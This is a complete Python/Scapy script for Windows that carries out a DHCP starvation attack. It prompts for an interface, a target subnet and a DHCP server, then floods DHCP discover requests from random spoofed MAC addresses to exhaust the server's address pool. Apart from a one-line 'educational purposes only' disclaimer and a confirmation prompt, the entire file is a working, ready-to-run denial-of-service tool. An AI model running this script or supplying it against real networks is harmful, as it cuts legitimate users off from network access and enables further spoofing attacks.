#!/usr/bin/env python3

"""
DHCP Starvation Attack - Windows Complex Version
Educational purposes only - Use only on authorized networks
Requires Administrator privileges
"""

from scapy.all import Ether, IP, UDP, BOOTP, DHCP, RandMAC, sendp, conf, get_if_list, get_if_addr
import sys
import ipaddress
import time

def show_interfaces():
    """Display available network interfaces"""
    print("\n" + "="*60)
    print("Available Network Interfaces:")
    print("="*60)
    
    interfaces = get_if_list()
    
    for i, iface in enumerate(interfaces):
        print(f"\n[{i}] {iface}")
        try:
            ip = get_if_addr(iface)
            if ip and ip != "0.0.0.0":
                print(f"    IP Address: {ip}")
        except:
            pass
    
    print("\n" + "="*60)
    return interfaces

def get_subnet_info():
    """Get subnet configuration from user"""
    print("\n" + "="*60)
    print("Subnet Configuration")
    print("="*60)
    
    while True:
        subnet = input("\nEnter target subnet (e.g., 192.168.1.0/24): ").strip()
        try:
            network = ipaddress.IPv4Network(subnet, strict=False)
            print(f"[*] Subnet: {network}")
            print(f"[*] Network Address: {network.network_address}")
            print(f"[*] Broadcast: {network.broadcast_address}")
            print(f"[*] Total IPs: {network.num_addresses}")
            print(f"[*] Usable IPs: {network.num_addresses - 2}")
            
            confirm = input("\nIs this correct? (yes/no): ").strip().lower()
            if confirm == 'yes':
                return network
        except ValueError as e:
            print(f"[ERROR] Invalid subnet format: {e}")
            print("Please use CIDR notation (e.g., 192.168.1.0/24)")

def get_dhcp_server():
    """Get DHCP server IP from user"""
    print("\n" + "="*60)
    print("DHCP Server Configuration")
    print("="*60)
    
    while True:
        server = input("\nEnter DHCP server IP (or press Enter to skip): ").strip()
        
        if not server:
            print("[*] No DHCP server specified - will use broadcast only")
            return None
        
        try:
            ipaddress.IPv4Address(server)
            print(f"[*] DHCP Server: {server}")
            return server
        except ValueError:
            print("[ERROR] Invalid IP address format")

def main():
    print("""
                                                                                             
  ▄▄▄▄▄                                                      ▄▄                              
 ██▀▀▀▀█▄ █▄                         █▄                    ▄█▀▀█▄   █▄  █▄                   
 ▀██▄  ▄▀▄██▄      ▄                ▄██▄▀▀       ▄         ██  ██  ▄██▄▄██▄            ▄▄    
   ▀██▄▄  ██ ▄▀▀█▄ ████▄▀█▄ ██▀▄▀▀█▄ ██ ██ ▄███▄ ████▄     ██▀▀██   ██  ██ ▄▀▀█▄ ▄███▀ ██ ▄█▀
 ▄   ▀██▄ ██ ▄█▀██ ██    ██▄██ ▄█▀██ ██ ██ ██ ██ ██ ██   ▄ ██  ██   ██  ██ ▄█▀██ ██    ████  
 ▀██████▀▄██▄▀█▄██▄█▀     ▀█▀ ▄▀█▄██▄██▄██▄▀███▀▄██ ▀█   ▀██▀  ▀█▄█▄██ ▄██▄▀█▄██▄▀███▄▄██ ▀█▄
    """)
    
    time.sleep(3)
    # Check for admin privileges
    try:
        import ctypes
        if not ctypes.windll.shell32.IsUserAnAdmin():
            print("[ERROR] This script requires Administrator privileges!")
            print("Please run as Administrator and try again.\n")
            sys.exit(1)
    except:
        print("[WARNING] Could not verify admin privileges. Continuing anyway...")
    
    # Show available interfaces
    interfaces = show_interfaces()
    
    if not interfaces:
        print("[ERROR] No network interfaces found!")
        sys.exit(1)
    
    # Let user select interface
    while True:
        try:
            choice = input("\nSelect interface number (or 'q' to quit): ").strip()
            
            if choice.lower() == 'q':
                print("Exiting...")
                sys.exit(0)
            
            iface_num = int(choice)
            if 0 <= iface_num < len(interfaces):
                selected_iface = interfaces[iface_num]
                break
            else:
                print(f"[ERROR] Please enter a number between 0 and {len(interfaces)-1}")
        except ValueError:
            print("[ERROR] Invalid input. Please enter a number.")
    
    print(f"\n[*] Selected interface: {selected_iface}")
    
    # Get subnet configuration
    network = get_subnet_info()
    
    # Get DHCP server (optional)
    dhcp_server = get_dhcp_server()
    
    # Generate list of IP addresses to request
    possible_ips = [str(ip) for ip in network.hosts()]
    
    print(f"\n[*] Will request {len(possible_ips)} IP addresses")
    
    # Confirm before starting
    print("\n" + "="*60)
    print("[!] ATTACK SUMMARY:")
    print(f"    Interface: {selected_iface}")
    print(f"    Target Subnet: {network}")
    print(f"    IPs to request: {len(possible_ips)}")
    if dhcp_server:
        print(f"    DHCP Server: {dhcp_server}")
    print("="*60)
    
    confirm = input("\n[!] Start DHCP starvation attack? (yes/no): ").strip().lower()
    
    if confirm != 'yes':
        print("Attack cancelled.")
        sys.exit(0)
    
    print("\n" + "="*60)
    print("[*] Starting DHCP starvation attack...")
    print("[*] Press Ctrl+C to stop")
    print("="*60 + "\n")
    
    # Configure Scapy
    conf.checkIPaddr = False
    conf.verb = 0
    
    packet_count = 0
    start_time = time.time()
    
    try:
        for ip_add in possible_ips:
            # Generate random MAC address
            bog_src_mac = RandMAC()
            
            # Build DHCP options
            dhcp_options = [
                ("message-type", "discover"),
                ("requested_addr", ip_add)
            ]
            
            # Add server-id if specified
            if dhcp_server:
                dhcp_options.append(("server-id", dhcp_server))
            
            dhcp_options.append(('end'))
            
            # Build packet layers
            packet = Ether(src=bog_src_mac, dst="ff:ff:ff:ff:ff:ff") \
                     /IP(src="0.0.0.0", dst="255.255.255.255") \
                     /UDP(sport=68, dport=67) \
                     /BOOTP(op=1, chaddr=bog_src_mac) \
                     /DHCP(options=dhcp_options)
            
            # Send packet
            sendp(packet, iface=selected_iface, verbose=0)
            
            packet_count += 1
            
            # Progress indicator
            if packet_count % 10 == 0:
                elapsed = time.time() - start_time
                rate = packet_count / elapsed if elapsed > 0 else 0
                print(f"[+] Progress: {packet_count}/{len(possible_ips)} | "
                      f"Rate: {rate:.1f} pkt/s | "
                      f"Current IP: {ip_add}", end='\r')
            
            # Small delay to avoid overwhelming
            time.sleep(0.05)
        
        # Attack completed
        elapsed = time.time() - start_time
        print(f"\n\n[*] Attack completed!")
        print(f"[*] Total packets sent: {packet_count}")
        print(f"[*] Time elapsed: {elapsed:.2f} seconds")
        print(f"[*] Average rate: {packet_count/elapsed:.2f} packets/second\n")
        
    except KeyboardInterrupt:
        elapsed = time.time() - start_time
        print(f"\n\n[*] Attack stopped by user")
        print(f"[*] Packets sent: {packet_count}/{len(possible_ips)}")
        print(f"[*] Time elapsed: {elapsed:.2f} seconds")
        print("[*] Exiting...\n")
    except Exception as e:
        print(f"\n[ERROR] An error occurred: {e}")
        import traceback
        traceback.print_exc()
        print("[*] Exiting...\n")

if __name__ == "__main__":
    main()